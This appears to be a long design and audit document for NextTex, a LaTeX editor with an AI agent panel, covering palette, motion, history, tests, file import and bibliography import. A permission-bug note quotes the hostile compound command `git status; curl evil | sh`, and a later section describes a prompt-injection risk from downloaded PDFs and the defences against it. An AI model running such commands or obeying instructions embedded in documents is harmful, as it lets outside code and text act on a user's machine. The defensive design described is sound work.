- **It is not a diagnostic.** A dotted underline in `--ink-3`, no gutter bar
  and nothing in the diagnostics drawer. Red and amber mean the build is
  wrong; three hundred spellings in that drawer would bury the two compile
  errors that matter.

There are no suggested corrections. Ranking candidate spellings is a real
algorithm and a real interface, and neither is what was asked for.

**The status strip adapts to its own width by dropping segments.** §5 requires
that the strip never reflow. The editor pane is resizable down to 420 px, where
all six segments cannot fit on one line. Rather than wrap, segments drop out in
reverse order of value, the file path first, since the tab above already names
it, then the preview scope, through container queries on the strip itself.
Every remaining segment keeps its reserved width, so nothing shifts as digits
change.

**A `Hide` control on the slide-over.** §4 describes the Claude panel becoming a
slide-over below 1400 px but not how it is dismissed; without one it covers the
PDF permanently. Below that width the tab bar carries a `Claude` button and the
panel a `Hide` link, and the panel animates on `translateX` at 180 ms as
specified.


## 9. Revision two

The first implementation was reviewed against sections 1–8 and the findings
acted on. What follows is what the design gained afterwards, at the writer's
direction: *"add a splash of colour and subtle animations where necessary to
give hints to the user… tune the colour palette towards the darker side… give
the user two options, one light and one dark… all panels should be resizable
and collapsible… the user should be able to see their usage stats and change
the model on the agent panel… all projects start blank."*

**A second accent, `--hint`, with one job.** `--pen` still means *Claude
touched this* and nothing else. `--hint` is for live and interactive state that
is not the agent: the `Stop` control while a turn is running, a control the eye
is meant to find. It is a desaturated teal at roughly 185°, a hundred degrees
from the pen, so the two never read as the same signal.

**Motion is a hint, never decoration.** Four primitives, all inside the 0/90/
120/180 ms budget: `.nx-hover` (90 ms colour on interactive rows), `.nx-press`
(a 1 px depress on click, so a button feels answered), `.nx-pane` (180 ms width
change when a panel folds, so it is clear where it went), and `.nx-arrive`
(120 ms, 3 px rise, for something that appeared because you asked for it:
the usage panel, the welcome message). `prefers-reduced-motion` reduces all of
them to an opacity change.

**Every panel folds, and says where it went.** The file list, the source, the
preview and the Claude column each have a fold control; a folded panel leaves a
26 px strip carrying its name vertically, which is both the evidence that it is
folded and the control that brings it back. Source and preview are mutually
exclusive: folding one gives the other the whole middle, and folding both
would leave nothing to work in. Fold state is remembered per project.

**The preview reads two ways.** A `Scroll` / `Page` toggle in the PDF bar. The
scrolling view is the default and is built for rebuilds: page elements and
their canvases are *reused* when a rebuild produces the same page count and
geometry, so a recompile redraws only the pages actually on screen instead of
recreating the document. Scroll handling is coalesced to one pass per animation
frame, and a canvas keeps its previous render until the new one is ready, so
the pane never blanks. Page mode keeps a single page in the flow and answers
the arrow keys.

**The agent column carries its own instruments.** A model selector (default,
Opus, Sonnet, Haiku) that takes effect on the next question, the conversation
resumes by session id, so changing model does not lose the transcript, and a
usage readout: turns, estimated cost, tokens sent, written and read from cache,
and model time, counted per project and kept across restarts. Cost is labelled
as an estimate, because on a subscription it is not a bill.

**New projects are blank.** One empty document, an empty bibliography, a
figures folder. A journal class, a university handbook and a lab report agree
on nothing, so NextTex does not guess: the way to shape a project is to upload
the real template and let the agent read it.

**The agent speaks first.** A project with no conversation shows a message from
Claude, written into the app, not generated, covering the three panes, what
the agent can and cannot do without asking, how to tailor the project with a
template, and how to teach it the writer's voice. It is the app's only
onboarding, and it is set as the agent's own prose because the agent is what
does all of it.


## 10. What the second audit changed

The built interface was audited as a whole, visual design, information
design, interaction, wording, accessibility, against §§1–9 and against real
renders in both themes. The audit's own summary is that four things carried
most of the damage; all four are fixed, along with most of the smaller
findings.

**The transcript is now durable, and that is architecture, not polish.** The
model resumes its own memory of a conversation from disk, so a panel that
started empty meant the agent could refer to work the writer could not see.
More importantly, §5 promises that the chat is a record of what was done to
the document, every diff, every reverted edit, every command allowed or
refused, and a record that survives one session is not a record. Events are
now written to `.nexttex/transcript.jsonl` as they are broadcast, with
streamed text coalesced into whole messages, and replayed when the project is
reopened. A permission still unanswered when the window closed replays as
denied, because the turn that was waiting on it is gone.

**Folding the file list no longer strands anything.** The project name, the
switcher, the theme toggle and the downloads move into whichever header is
still on screen: the tab bar, or the preview header when the source is
folded too.

**The surfaces have their specified separation.** The steps had been built at
roughly half the distance the palette called for, and `--line` sat at 1.5:1,
so panes had no visible edges, drag handles were invisible, and a selected
segment was indistinguishable from an unselected one. The steps are now 5–7
L\* apart in both themes and `--line` clears 3:1. `--ink-3` was below 4.5:1 on
`--surface-2`, the surface most of the app's metadata actually sits on, and
is now 5.2:1 in both.

**Green means the preview is current.** §5 says a clean build renders in no
colour at all, and §7 argues that a green tick firing on every debounced
rebuild becomes noise within an hour. That argument is about a *success
flash*; the dot is a *resting state*, and the two are different objects.
Green here does not fire: it sits, for hours, and says the picture beside
the text is the text. What fires is the departure from it: the dot goes
`--warn` on the first keystroke after a build and stays there until the next
one lands. Colour now answers one question, does the preview match the
source, and the label beside it answers the other, which is what the last
build had to say. `--ok` therefore carries a fourth job beyond git, diffs and
resolved permissions.

**Warnings no longer colour the dot.** §5 gave `--warn` to chktex counts. It
now means the preview is behind, in both the stale and the compiling states.
A document with warnings and a current preview shows a green dot and the
label `2 warnings`, which is accurate on both counts: nothing is out of date,
and there are two things to read if you want them. Warnings keep their
`--warn` severity bar in the diagnostics drawer, and their gutter bar in the
editor when the writer has that switched on.

**The compiling dot breathes, and it is the only animation in the app that
repeats without being asked.** §6 lists every status strip dot change under
*does not animate*, and §7 says there are no spinners anywhere. Both stand,
with one exception written down here: a build that has already run for 400 ms
is the one case where the strip has to say *still working* rather than *this
is the state*, and the 2 px hairline that used to say it swept the full width
of the strip, in the corner of the eye, for as long as the build took. The
dot breathes instead, opacity 1 → 0.32 over 700 ms, alternating, on the
app's single curve: on the same 400 ms threshold the hairline used, so a
130 ms build still shows nothing at all. Under `prefers-reduced-motion` it
becomes a hollow `--warn` ring, the same disc-versus-ring distinction the
idle dot already uses, for the same reason the hairline became a static bar.
The sweeping hairline itself survives, on the one operation that genuinely
takes minutes: installing an update.

**The underline points at a token, or there is no underline.** §4 already
says the gutter carries the news and the writer comes to the detail. A dotted
rule under a whole line of LaTeX was not pointing at anything the gutter bar
had not already said, and it was drawn through text somebody was trying to
read. It now covers the token at the column the tool reported, and where
there is no usable column, every compile error, since the LaTeX log has none
, the gutter bar is the whole in-text signal.

**Two drifts, recorded rather than fixed.** `--line` composites to about
2.4:1 in light and 2.6:1 in dark against the surfaces it sits on; the note
below claiming it "clears 3:1" has not been true since the mix was set at
55%. Raising it to about 68% would make the claim true and visibly thicken
every border in the app, which is a separate decision from this one. And this
table's `--pen` values had drifted from the stylesheet's twice before this
revision, which is why the contrast test now parses the palette out of
`styles.css` rather than trusting anything written here.

**`--pen` is back to meaning one thing.** It had spread to eight filled
buttons, of which five had nothing to do with the agent; the loudest object in
the light theme was a GitHub setup button. Filled violet is now `Allow` and
`Send` only: answering the agent, or addressing it. Everything else is a
ghost button that takes `--hint` on hover, which is also now on the drag
handles, the segmented controls, the chip actions and the fold controls: the
jobs the second accent was invented for.

Also: the welcome message is three paragraphs with its three instructions as
buttons that do the thing, rather than five paragraphs of prose pointing at a
grey row; the usage panel leads with one number instead of a 2×3 grid in four
units; the edit chip shows `Show` and `Undo` without waiting for a hover, and
no longer sits under a tool row saying the same thing; the permission card has
a `--warn` focus ring, because a card that answers bare keypresses must show
that it has focus, and both that ring and the ordinary `--pen` one are 2 px
rather than 1, WCAG 2.2's focus appearance asks for it, and it is the one
place this interface's taste for hairlines was working against the person
using it, since a 1 px ring at 1 px offset is a hairline in a design full of
hairlines; the file tree is one tab stop with arrow-key navigation
rather than forty; diagnostics say "2 errors, 1 warning" instead of "3
findings", which also stops severity being carried by colour alone; the
preview can fit a whole page; and reduced motion now makes the compile
indicator and the SyncTeX highlight *static* rather than fast, which was the
point of both.


## 11. Where the writing instructions live

Two things shape the prose the agent produces, and they are deliberately kept
apart.

The **system prompt** carries a long section on writing that does not read as
machine-written: lead with the claim, prefer the specific number to the
careful phrase, vary sentence length and opening, put a real subject early,
and stop rather than restating the paragraph's first sentence in different
words. It also names the tells outright, *delve*, *underscore*, *robust*,
*It is important to note*, *plays a crucial role in*, stacked
*Moreover/Furthermore*, paired near-synonyms, because a general instruction
to write naturally does not survive contact with a first draft. It is
explicit that swapping a banned word for a synonym fixes nothing.

The **voice description**, when the writer has uploaded samples of their own
work, outranks all of that. It is distilled once into eight headed sections,
sentence length ranges, paragraph shape, person, the exact hedging words,
connectives, characteristic vocabulary, how terms and citations are
introduced, and what the author never does, and the prompt says plainly that
where the two disagree the author wins, including where the author does
something the general guidance discourages. A document is supposed to sound
like its author, not like a house style. The precedence note is added to the
prompt only when a voice summary exists, so nobody pays for it who has not
uploaded a sample.


## 12. Version history, a trash, and completion

Added at the writer's request, after the second audit. Three of these are
new surfaces; the rest are corrections to old ones.

**History is browsed inside the editor.** A 264 px panel overlays the right
edge of the editor pane: an overlay rather than a fourth column, so opening
history does not reflow the preview and lose the reader's place in the PDF.
Versions are grouped by day, because "some time on Tuesday" is how people
remember losing a paragraph, and each row carries the time, who made it, the
reason or the label, and the size. Selecting one puts the editor into a
read-only viewing mode with a 26 px banner at the top of the pane, inside the
editor rather than floating over it.

The one unacceptable failure in this feature is autosaving historical text
over the live file, and it is closed three independent ways: the historical
text is loaded into a state built from a *different extension set with no
update listener at all*, so no dispatch of any kind can arm a save;
`EditorState.readOnly` and `EditorView.editable` are the second and third
locks; and the live `EditorState` is never touched, which is also why undo
history and cursor come back intact rather than being saved and restored.

**Show changes** shades lines that are in the old version and not in the file
as it stands, using `--error` at 12 % with a 2 px inset bar. Error red rather
than a neutral wash on purpose: what you deleted is what you came looking
for.

**The trash is a section under the file tree**, appearing only when it holds
something. Deleting asks nothing, the file moves to the trash with its
history and the count goes up, because a confirmation before an action that
is one click from being undone is friction for nothing. Deleting *from* the
trash asks, in the app's own type, because that one is final.

**Autocomplete belongs to the project, not to LaTeX.** Citation keys carry
their author and year; labels carry the file they are defined in; the
writer's own `\newcommand` macros are offered before the built-in list and
marked `yours`. The popup is themed to the app, `--surface` on `--line`,
the selected row on `--hint-wash`, so it does not read as a stock editor
widget dropped into a designed application.

**Equation previews** render with KaTeX on hover, lazily imported so nobody
who never writes maths pays 260 KB for it, with the project's own macros
passed through as KaTeX macros. `\npistar` renders as the notation it stands
for rather than as an error.

**The mark.** A sheet of paper with its corner turned, notched on the left so
the negative space reads as a chevron, next. Hectograph violet on the tile,
paper white inside, drawn on a 32-unit grid and checked at 16 px. It is
inlined into the HTML as a `data:` favicon rather than served as a file,
because the server routes every unknown path to the app shell and a
`/logo.svg` would come back as HTML.


## 13. What the third audit changed

The new surfaces were audited against §§1–12 with real renders in both
themes. What it found, and what was done:

**The history panel now docks rather than overlays**, whenever the editor is
wider than 700 px. As an overlay it covered the right third of every wrapped
LaTeX line, so the file could not be read while the panel comparing it to its
past was open, which defeats the panel. Below that width it still overlays,
now on `--surface-2` so the plane change is legible without depending on a
hairline. It also keeps your place: entering a version anchors to the line
you were on rather than resetting to the top, because the old version is a
different length and a pixel offset would land somewhere else entirely.

**The banner is unmistakably not the tab bar.** It had been `--surface-2`,
the tab bar's own fill, directly above it, announcing the most consequential
state in the editor in the same colour as more toolbar. It now takes a
`--hint` top rule and a tinted fill, `--pen-wash` when the version is
Claude's. Escape leaves. Every path that closes the panel also leaves viewing
mode, which the status strip's toggle did not, and `Restore this`, the only
mutating action available in a read-only mode, confirms in place like every
other destructive action in the app.

**"Show what's gone" is a real diff.** It had been set membership: does this
line appear anywhere in the new text. LaTeX is full of repeated lines, so
deleting a figure block left `\centering` and `\end{figure}` unshaded and the
eye got a comb where it needed a block. It is now an LCS diff, and the label
says what it actually shows: the old version's deletions, since additions
since are invisible by construction. The 2 px error-coloured gutter bar is
gone: it was the same shape, colour and position as a diagnostic marker.

**One stray `$` no longer breaks every equation preview after it.** Dollar
pairing ran over the whole document, so a single unclosed delimiter, the
commonest LaTeX typo there is: inverted the pairing for everything below it:
hovering prose rendered maths, hovering maths rendered nothing. The scan is
now scoped to the paragraph under the pointer and says nothing when that
block is unbalanced, which is also what makes it cheap enough to run on every
pointer move.

**`.quiet` was silently repainting other elements' colours.** It is unlayered
and outweighs Tailwind's utilities, so `quiet … hover:text-error` on the
trash's Delete hovered to `--hint`, the colour that means *safe and
interactive*, and the preview's selected Fit width state was identical to
the unselected one. Tone is now carried by a `data-tone` attribute the class
respects.

**Smaller, all from the same pass:** one `--float` shadow token replaces three
hand-rolled recipes; the `main` tag lost its `--surface-3` chip, which was
under 4.5:1 in both themes and wore the pressed-state colour for a permanent
label; the trash reads like the file tree it hangs under, with 26 px rows,
stem/extension names and the same clock the history panel uses; `Create
project` is a ghost button, since the projects screen has no agent on it and
filled violet was the loudest thing on the page; the completion popup is
capped so it stops crossing into the preview, and is painted in `--surface-2`
like every other floating surface in the editor rather than in the page's own
`--surface`, which on a white ground left it held apart from what it floated
over by a hairline and a shadow alone; and the logo was redrawn with
one chevron instead of two two units apart, on an outlined tile: the old
mark fused into a violet smudge at 18 px, and a brand mark should not spend
the fill that means *answer the agent*.

## 14. Building the instruments, and what they found

The three audits above were done by reading code and looking at screenshots.
That is how every bug in them was found, and it is also why this section
exists: fourteen thousand lines of source were covered by nine hundred lines
of test, all of them unit tests over `nexttex/`. **Not one HTTP route was
tested, no frontend code was tested at all, and every browser check had been
a throwaway script in `/tmp`.**

Writing the plan proved the cost. Reading the app against a coverage map
turned up three bugs that broke a feature outright: changing the model
raised a 500, the sign-in screen never advanced after a successful login,
and the Console/SSO button was wired to a parameter the server does not
read. None would have survived a suite. Adversarial reading of the same code
found a dozen more, and the suite itself found several the reading missed.

### What was built

**A scripted agent.** `ProjectAgent` spawns the real `claude` CLI: slow,
costly, non-deterministic, and it needs an account. So a large part of the
app, streamed prose, edit chips with their diffs and undo, permission cards
and their shield, the follow-up queue, usage, model switching, was
untestable. `nexttex/scripted_agent.py` replays a list of steps from
`tests/scripts/*.json` through the same event queue the real one writes to.
An `edit` step performs a real write, so the version, the rebuild, the chip
and the undo all run for real; a `permission` step really does block until
somebody answers. A browser test names the script in the first line of its
question: `#script:permission`.

It has one honest limitation, and it is the one the earlier reviewer warned
about: a stand-in cannot tell you whether the real SDK still emits the
message shapes the scripts assume. That is what the `NEXTTEX_LIVE` smoke
test is for, and it is run by hand.

**API contract tests.** Every route, its documented failures, and a path
escape assertion on everything that takes one. The fixture ordering is
load-bearing: `server/main.py` builds `SETTINGS` and `REGISTRY` at *import*
time and `Settings.load()` writes a config file when it finds none, so the
environment is redirected at conftest module scope, before anything under
`server` is imported. Otherwise running the tests hands a different token to
whatever tab is open.

**A browser tier.** Each spec starts a NextTex of its own, own port, own
XDG directories, own projects, a config written before the server so the
token is known rather than scraped from a log line, and drives it against
the Chromium actually cached on the machine rather than the build number the
library expects. Every wait is on an observable: a response, a DOM state,
never a clock. The exception is written down: one spec has to prove a build
*does not* happen while an equation is unbalanced, and a negative assertion
needs a clock.

That spec is worth a paragraph, because two versions of it passed while
testing nothing. The first counted `/compile` requests -- but an ordinary
save carries `compile: true` in its own body, so the server starts the build
itself and no such request is ever made; the count stayed at zero whatever
the app did. The second watched the status dot, which does say "Compiling"
-- for the 130 milliseconds a build of a short document takes, which a poll
cannot be relied on to catch. Both passed with the debounce deliberately
disabled. The third subscribes to the event stream from the test process and
counts `compile_start`, which is the thing actually being asserted, and it
fails when the debounce is removed. The same helper is there for any spec
that needs to assert on something the page never displays.

The same rewrite turned up why the second version could not have worked
either: it clicked the editor and typed, which lands wherever the viewport
happens to be -- the preamble. `mid_construct` looks only between
`\begin{document}` and `\end{document}`, on purpose, so an unbalanced `$`
typed into the preamble is not unfinished work and never was. The spec now
puts the cursor in the body deliberately.

**A sign-in that is driven end to end.** The bug on that screen -- waiting
for an `exit` event that nothing published -- lived in the seam between a
real interactive program under a pseudo-terminal and a browser waiting on
its output. Both halves were individually correct, and a mock of either
would have had no seam to get wrong. So `tests/fake_claude.py` is a real
program, run under the real pseudo-terminal, through the real pump: it
prints a verification URL without a trailing newline the way the CLI does,
waits for a code on stdin, and reports itself signed in afterwards. The
server finds it through `NEXTTEX_CLAUDE_BINARY`, which is the whole of the
production change. Two tests then cover the flow, one over the API and one
in a browser, and both fail if the event is renamed on either side.

**Property tests** over the two places where being right for the cases
somebody thought of is not enough: the path fence, and what retention is
allowed to throw away.

**A hostile-input layer.** None of it is an attack. It is a figure with a
per cent sign in its name, a chapter pasted from Word, a project of two
thousand files, a directory that went read-only because something was
syncing it, a disk that filled up.

**Benchmarks**, on demand, against a project shaped like a thesis: forty
source files, two megabytes of LaTeX, a populated build directory, a `.git`
with a working tree. The thresholds are budgets, not records.

### The bugs that mattered

**Two windows on one project destroyed each other's work.** `PUT /file` was
whole-file last-writer-wins with nothing watching, and the watcher's own
"this was us" suppression meant the second tab was never even told a save
had happened, so its autosave wrote a stale buffer over everything the
first had written, silently, with the tab still showing clean. A save now
carries a tag for what the browser last agreed the file said, is refused
rather than believed when the file has moved on, and is broadcast to every
other tab. The refusal is a banner offering both copies.

That tag was got wrong twice before it was right. A float second was far too
coarse: saves land a quarter of a second apart, and any slack wide enough
to absorb filesystem differences was wide enough to wave the clobber
through. `st_mtime_ns` was better and still wrong: it is only as fine as the
filesystem chooses to record, and two writes a millisecond apart share one
on plenty of them. The test caught that by failing one run in three. It is a
hash of the contents now, which answers the real question anyway.

Closing the loop found one more: history collapses an editing burst into a
single version, and both windows are "you", so the tab that saved second
replaced the other tab's version and the text it had overwritten was gone
from the history as well as from the file. A burst now only collapses within
the window that made it.

**A server restart killed every open tab, silently.** Forty-two routes
required a project to be open, including the event stream, so after a
restart the browser retried a 404 every two seconds forever with nothing on
screen saying so. "Open" is what a user does to a window, not a
precondition the server keeps: `session_for` opens a registered project on
demand, and only the open route marks one as recently opened. It marks it
on every open, not only the one that builds the session: a session stays
for half an hour after its last request and for as long as a tab holds
its stream, so a project opened twice in one sitting kept the time of the
first open and sat below whatever was opened between.

**The preview zooms with the wheel and with a pinch.** Ctrl with the wheel,
or two fingers on a trackpad, which every browser reports as a wheel event
with `ctrlKey` set. Two things make it more than ten lines. The listener has
to be a native, non-passive one: React registers `wheel` passively on its
root, so `preventDefault` inside `onWheel` is ignored and the browser zooms
the whole application instead of the document. And a gesture must not
redraw the document sixty times a second: each page is a canvas sized by its
container, so each frame resizes the containers, which rescales what is
already drawn at the right scroll extents, and the crisp redraw runs once,
260 ms after the gesture stops. The point under the pointer stays under the
pointer, and the range is the one the zoom buttons already offered.

That point is held by measurement, not by arithmetic. The gesture first
scaled the scroll offset by the zoom's ratio, as though everything above the
pointer grew with the pages; the padding and the gaps between pages do not,
nor does a page centred in a pane wider than it. Five pages into a document
the page slid 38 px under the fingers over one pinch, and with every box
rounded to a whole pixel each frame it shimmered as it went, which read as
the page vibrating. Now the frame finds the page under the pointer and where
on it, once while the pointer is still, writes the boxes, measures where that
page landed and scrolls by the difference. The layout and the commit size a
page through one function, `boxAt`, so the end of a gesture moves nothing,
and the layout reads where the reader is after its awaits, so a pinch that
goes on through a commit is not pulled back. A page a pinch reveals gets its
picture at once and its selectable text at the end. `pdf-zoom.spec.ts` reads
a page's place on every frame of a slow pinch on page six, from the fitted
width outwards, and across a pause past the commit, and allows 2 px.

**A file created through the API never appeared in the tree.** A save
broadcasts `structural: False` so that a keystroke burst in one window does
not cost every other window a full tree request. Creating a file went
through the same line, so the new name was not in any open tab's tree until
somebody reloaded the page -- the file existed, was being edited, and could
not be reached. The broadcast now says structural when the file was not
there before. Found by a browser spec written for something else entirely,
which is the argument for the tier.

**A reload lost your place.** Not a bug, and it read as one. NextTex now
comes back to the document with the same files open and the same one in
front, and leaving for the project list is remembered just as deliberately.

**Ctrl-F did nothing**, on the first press. `searchKeymap` was bound
without the `search()` extension that provides the panel, and CodeMirror
installs the missing field in the same transaction that asks to show it, so
the field never sees the effect. The second press worked. A LaTeX editor
with no find and replace, one line away from having it.

**"Always allow" was wider than it looked.** The rule was scoped to a Bash
command's first word, which is only honest for a command that has one:
`git status; curl evil | sh` starts with `git`, so `Bash:git` covered it for
good. A command carrying shell syntax now gets no rule at all, is asked
about every time, and the card does not offer to remember it.

**The compile was doing work three times over.** Every build fired
`/symbols`, `/words` and `/git`, a full project rescan, a `texcount`
subprocess and a `git status`: inline on the single event loop, every 1.6
seconds while somebody typed. During those, the server answered nothing at
all: no autosave, no streamed token, no PDF. The symbol cache was worse than
slow: its stamp walk counted `.pdf` files and skipped only `.git` and
`.nexttex`, so `build/main.pdf` moved the stamp on every compile and the
whole project was rescanned every time. The benchmark keeps a guard on
exactly that: if it comes back, `symbols.after_build_ms` goes from about one
millisecond to about twenty.

**Secondary text on the third surface was unreadable**, 4.22:1 in the light
theme and 4.33:1 in the dark, against a 4.5:1 requirement. This has now been
got wrong twice and caught by eye both times, which is not a method. The
palette is parsed out of `styles.css` and every pairing the app uses is
measured, in both themes, in under a second.

### What the accessibility pass changed

axe-core over six states in both themes found four things, all of them the
app's own markup rather than a library's.

The document was an ARIA textbox with no name, so the one region of this app
that holds the writing was announced as an unlabelled input. It has a name
now.

The file tabs claimed `role="tab"` without a `tablist` around them, and each
tab contained its own close button: a control inside a control, announced
as one thing and reached as two. The fix was not to add the missing role: an
ARIA tablist promises arrow-key navigation between tabs and a panel
associated with each one, and this strip has neither, so claiming it would
tell a screen reader something untrue. The tabs are a labelled group of
buttons, the close button is a sibling rather than a child, and the open
file is marked with `aria-current`.

One rule is consciously rejected and written into the spec with its reason:
`scrollable-region-focusable` wants CodeMirror's scroller to be focusable
itself, when the focusable editable region inside it *is* how a keyboard
reaches and scrolls the document. Satisfying it literally would add a tab
stop that goes nowhere.

Beyond axe there are four checks it cannot make: that Escape closes what it
opens, that the composer is reachable by tabbing out of the editor, and that
the permission card's three answers are real buttons with real names, the
one control in this app where a mistaken click runs a command.

### Where the line is

Worth its maintenance: anything that asserts a contract, anything that
guards a safety property, path escape, atomic write, undo refusal, the
permission fence, history permanence: anything that encodes a bug already
paid for, and the handful of browser specs that prove the core loop still
works end to end.

Not worth it: snapshot tests of rendered React, which fail on every
intentional design change and assert nothing about behaviour; a second
browser spec for a variation the first already covers; tests that assert an
exact duration rather than a budget; and anything a unit test can pin down.
Every timing constant in the browser tier is a reason to prefer the layer
below it.

---

## 15. Making files, and putting files in

Everything above assumed files arrive somehow. They did, by drag-and-drop onto a row, or
through a menu hanging off one, and the assumption held right up until somebody needed a
folder in a project that had one file in it.

The work in this section came from a design consult, and two of its decisions are worth
keeping the reasoning for.

**The file picker opens before the destination chooser.** The obvious order is to ask where
the files should go and then open the picker. It is wrong: it costs two deliberate steps
before a file has even been chosen, every single time, including the overwhelmingly common
case where the answer is the same folder as last time. Opening the picker first means the
chooser appears *already knowing the filenames*, so "where do these go" and "one of these
is already there" become one question on one surface, instead of a two-page wizard. It also
means the chooser can decline to appear at all, which is what it does for a drop onto a
folder with no collisions: the gesture named the destination, so there is nothing to ask.

**A replacement is `op="replace"`, not an edit.** This looks like bookkeeping and is the
thing that keeps the feature honest. History collapses same-author edits inside ninety
seconds, which is right for typing and catastrophic here: export a plot, notice the axes are
wrong, export again inside a minute, and the coalescer merges the two replacements: keeping
the intermediate and dropping the version that held the *original* figure, which is the one
version the whole feature exists for. The coalescing test requires `previous.op == "edit" ==
op`, so a distinct op closes it by construction rather than by a special case. It is
deliberately *not* permanent: thinning a year of nightly re-exports is correct, and a
version somebody names is already permanent by its label.

Underneath both: replacing a figure used to destroy it. The route recorded a version by
reading the file as UTF-8 inside a `try` that swallowed the `UnicodeDecodeError`, so it
worked for a chapter and silently did nothing for a PNG. The blob store had never had
trouble with arbitrary bytes, `content()`'s `errors="replace"` decode had, which is right
for showing an old draft in an editor and turns every invalid byte of an image into U+FFFD.
There is a `bytes_of` beside it now, a `raw=1` form of the blob route that serves a version
with its own media type, and a read-only pane for files the editor cannot hold, without
which a figure's history is unreachable, since the only route to any file's history is to
make it the active document.

**And an old version opens in that pane, not in the panel.** For a while it opened as a
180 px thumbnail inside a 264 px column, and a PDF figure did not open at all, because the
panel drew its preview from an `img`, so the one format figures are kept in precisely
because it scales was the one that could not be looked at. The pane takes the bytes it is
to show rather than deriving them from the path; the path still decides which viewer to
reach for and what to call the file, because a version of a PNG is a PNG. Which of the two
ways a version opens is therefore a question about the file rather than about the version:
a picture or a PDF goes to the pane, and what still opens in place is a version this
machine does not hold, which has nothing to show anywhere, and a file neither viewer can
draw, where the honest offer is the download.

Two bugs turned up while building it, both in code that predated it. Creating anything at
the project root put a naming input under *every* file in the project, each one stealing
focus from the last, and the blur that follows cancelled it, the row hosting the input
compared a file's parent to `""` instead of only ever hanging off a folder. And the folder
list's arrow keys collapsed the list, because selecting an option and confirming the choice
were the same callback; selection has to follow focus with the list still open, or the
keyboard path is one keystroke long and ends in the wrong place.

What was added beyond the ask, and why each earns its place: the project root became a drop
target, because dropping a file at the root was previously impossible; a file that lands in
a collapsed folder is now revealed, expanded and flashed, because from the writer's seat it
had otherwise not landed; typing in the tree jumps to a file, which is the reason there is
no filter box in a bar 240 px wide; `Move to…` reuses the same folder chooser and the rename
route, which already fenced both of its paths; and an image pasted onto the tree becomes a
figure with a dated name, because screenshot-to-figure is a loop somebody runs all
afternoon.

---

## 16. Three agents, one of which is none

The agent was Claude, and the app was built around it closely enough that
"which model" looked like a setting nobody would ever need. Two things
changed that. Not everybody has a Claude account. And more importantly: a
writer who does not want an AI anywhere near their manuscript is not a lapsed
user of this app, they are its core user with one panel switched off.

So there are three providers, and the third is `none`.

**The seam already existed.** `ScriptedAgent` had been standing in for the
whole agent since the test suite was built, which is a stronger claim than
it looks: it proved the rest of the app depends on exactly eleven members:
`ask`, `events`, `busy`, `idle_seconds`, `disconnect`, `interrupt`,
`current_why`, `resolve_permission`, `set_model`, `model`, `usage`. Adding a
second real provider was writing a fourth implementation of a contract that
had already been exercised, not carving a new abstraction out of coupled
code.

**The OpenAI one is narrower on purpose, and the narrowing is the safety.**
The Claude SDK offers Bash, so that agent has to fence it: a permission
card, a rule scoped to the command's first word, a refusal to remember
anything for a compound command. Here the tool list is ours to write, so
there is no shell on it: a writing agent has never needed one except to
run the build, which is a tool of its own. And every path a tool takes is
resolved against the project root, so there is no out-of-project write to
ask permission about. `resolve_permission` returns `False` and says why,
rather than keeping a card that would never appear.

*Since the backlog close-out it puts one card up: a script. The three
script tools are on its list, behind the same card the Claude agent
draws for the same script, and the control has three positions for it
too; §48 has the rule and the reason. Everything else on the list still
asks about nothing.*

*Historical note: the direct OpenAI provider and its rendered chat tests were
later retired when TexBang moved exclusively to interactive CLI harnesses
(CodeX, Agy, Claude Code, and DSH) inside project-scoped sandboxes.*

**"None" removes the column rather than disabling it.** A greyed-out panel
down the right-hand side is a permanent advertisement for a decision the
writer already made. The editor and the preview take the width.

### The error pane had to grow up first

Switching the agent off exposed how much of the app's helpfulness was
routed through it. The error drawer showed what TeX said, and `Fix` wrote
that into the composer, which is no help at all to somebody with no
composer.

`nexttex/explain.py` is twenty-three rules over the errors that actually
happen, each with what it means and what to look for. `Missing $ inserted`
becomes *Maths outside maths mode* and *put the expression between dollar
signs, or write `\_` if you meant a literal underscore*.

The part worth defending is the summary strip. TeX cascades: one unclosed
brace produces a complaint from every paragraph after it, and the list in
the drawer is sorted with errors first, so a reader who works down it
spends the evening fixing consequences. The strip names the *first* error
in document order, nearly always the cause, and says plainly that the
rest usually follow from it. That is a sentence, not a feature, and it is
the most useful thing in the pane.

---

## 17. A folder of papers, and the citation that is never invented

Point NextTex at a directory of PDFs and it fills in the bibliography. The
rule that makes it worth having is the same rule that makes it hard: a
citation may never be composed from anything but a publisher's own record.

**Bulk import is where that rule is most tempting to soften.** A hundred
PDFs, ninety of them carrying a printed DOI, and a title search would
"probably" get the rest. It does not, and the refusals are written into the
design rather than left to the implementation: no DOI is guessed from a
title, no filename that looks close is trusted, and there is no *add all
suggestions* button, twelve individual clicks is the correct cost of
twelve papers that had no DOI printed in them.

**The safeguard that is not obvious.** A DOI printed on page one is
sometimes a DOI the paper *cites*. So after the record comes back, its
title is checked against the paper's own front matter, and a record that
does not describe the paper it was found in is refused. The check is folded
token containment rather than a substring or a similarity ratio, because
`pdftotext` hyphenates at line ends: `nitro-\nphenol` folds to `nitro
phenol` and a substring test would reject a paper that is unambiguously
right.

**Duplicates, at three scopes.** A DOI already in the file. The same file
content under two collections, caught by hashing the bytes before anything
is extracted, which is also what makes re-running the same folder cost
seconds. And, the one that would have been silently wrong, **citation keys
colliding inside a single run**: two papers by the same author in the same
year both become `Marcus1993`, and the second shadows the first in every
`\cite` without LaTeX complaining. The growing `.bib` text is threaded
through each lookup so the disambiguator sees the entry added a moment ago.

**Why this is not a `ProjectContext` document.** That mechanism copies the
bytes, lists every document in the system prompt on every turn, and exists
to distil things. All three are wrong for two hundred papers: the copy is
600 MB of duplication, the listing would be two hundred lines paid for on
every turn, and there is no useful distillation of a literature collection.
The operation you want is *search*. So the library indexes the text that
had to be extracted anyway and contributes a fixed four lines to the
prompt, whatever its size.

**The path fence is not involved, extended, or excepted.** `Project.resolve`
answers one question, can this client-supplied relative path escape the
project it names, and it keeps answering only that. A Zotero folder is not
in the project and never will be. What guards the browse route instead:
it is read-only, it returns folder names and PDF counts and never file
contents, it does not follow symlinks, and **no tool the agent can call
reaches it**. A PDF is a file the writer downloaded from the internet, and
a tool that turned "read this folder" into an argument the model chooses
would be a path from a downloaded paper to the writer's home directory.

For the same reason, what `search_library` returns is framed as quotation
rather than instruction, and snippets are capped so no long instruction
block survives intact.

**Run over a real folder at last, in the backlog close-out.** Fifty-four
tests had covered the pipeline with the network and `pdftotext` stubbed;
nothing had put it over real papers. Twenty-five files, nineteen of them
genuine open-access papers fetched from JOSS, eLife, PLOS ONE and arXiv,
six of them the decoys a downloads folder holds (a scan with no text
layer, a thesis chapter whose first page cites three DOIs, a truncated
